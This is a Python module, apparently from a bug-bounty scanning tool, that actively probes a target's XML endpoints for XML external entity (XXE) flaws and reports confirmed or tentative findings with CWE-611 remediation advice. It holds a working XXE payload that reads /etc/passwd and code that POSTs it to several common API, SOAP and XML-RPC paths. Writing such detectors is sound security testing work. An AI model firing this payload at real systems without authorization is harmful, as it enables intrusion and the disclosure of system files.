"""XML external entity (XXE) detector (active).

Confirmation rule: **confirm, don't guess.** We POST a classic external-entity
XML document (``<!ENTITY xxe SYSTEM "file:///etc/passwd">``) to endpoints that
plausibly accept XML and only report a Critical finding when the response
actually echoes /etc/passwd content — ``lfi_confirmed`` proves the external
entity resolved and the file was read back. A bare 200 or an XML parser error
is NOT a confirmed finding; an error that merely mentions DOCTYPE/entity may be
emitted as an optional Low/tentative "XXE surface" note.
"""

from __future__ import annotations

import re
from urllib.parse import urlsplit, urlunsplit

from bounty_recon.core.http import http_get
from bounty_recon.core.models import Finding
from bounty_recon.detect._active import lfi_confirmed

# Classic error-based / file-read XXE payload.
XXE_PAYLOAD = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<foo>&xxe;</foo>'
)

# Extra candidate endpoints that commonly accept XML bodies.
_XML_ENDPOINTS = ("/api", "/api/xml", "/soap", "/xmlrpc.php", "/services")

# Response that looks like an XML parser complaining about a DTD / entity,
# without any file content — a conservative "surface reachable" signal.
_XML_ERROR_RE = re.compile(
    r"(doctype|external entity|entity\b|dtd|xmlexception|"
    r"saxparse|not well-formed|xml parsing)",
    re.I,
)


def _looks_like_api(path: str) -> bool:
    low = path.lower()
    return any(tok in low for tok in ("api", "xml", "soap", "rpc", "service", "graphql"))


def _candidate_endpoints(target: str) -> list[str]:
    parts = urlsplit(target)
    base = (parts.scheme, parts.netloc)
    endpoints: list[str] = []

    def _add(path: str) -> None:
        url = urlunsplit((base[0], base[1], path, "", ""))
        if url not in endpoints:
            endpoints.append(url)

    # The target path itself, only when it already looks API/XML-ish.
    if parts.path and parts.path != "/" and _looks_like_api(parts.path):
        _add(parts.path)
    for path in _XML_ENDPOINTS:
        _add(path)
    return endpoints[:6]   # cap candidate endpoints


def run(target: str, result=None) -> list[Finding]:
    findings: list[Finding] = []
    headers = {"Content-Type": "application/xml"}

    for endpoint in _candidate_endpoints(target):
        try:
            status, _hdrs, body = http_get(
                endpoint, headers=headers, method="POST",
                body=XXE_PAYLOAD, follow=True, timeout=8,
            )
        except Exception:
            continue

        text = (body or b"").decode("utf-8", "replace")

        if lfi_confirmed(text):
            findings.append(Finding(
                severity="Critical",
                title="XML external entity (XXE) — external file read confirmed",
                target=endpoint,
                confidence="confirmed",
                detector="detect.xxe",
                evidence=(
                    f"POST XXE payload to {endpoint} → HTTP {status}; response echoed "
                    "/etc/passwd content (root:x:0:0:), proving the external entity "
                    "(file:///etc/passwd) resolved."
                ),
                remediation="Disable DTD processing and external-entity resolution in the "
                            "XML parser (e.g. FEATURE_SECURE_PROCESSING / "
                            "disallow-doctype-decl); never expand SYSTEM entities.",
                cwe="CWE-611",
                tags=["xxe"],
            ))
            break   # one confirmed endpoint is enough

        # Optional, conservative: parser reachable but no file read. Only when the
        # endpoint actually PROCESSED the XML (200/500) — a 401/403 is the server
        # rejecting the request, not an XML parser erroring, so it is NOT a signal.
        if status in (200, 500) and _XML_ERROR_RE.search(text):
            findings.append(Finding(
                severity="Low",
                title="XML parser reachable (XXE surface)",
                target=endpoint,
                confidence="tentative",
                detector="detect.xxe",
                evidence=(
                    f"POST XXE payload to {endpoint} → HTTP {status}; the endpoint parsed "
                    "the XML and returned a DOCTYPE/entity-related error, but no file "
                    "content was echoed (not confirmed)."
                ),
                remediation="Disable DTD processing and external-entity resolution in the "
                            "XML parser before this surface becomes exploitable.",
                cwe="CWE-611",
                tags=["xxe"],
            ))

    return findings
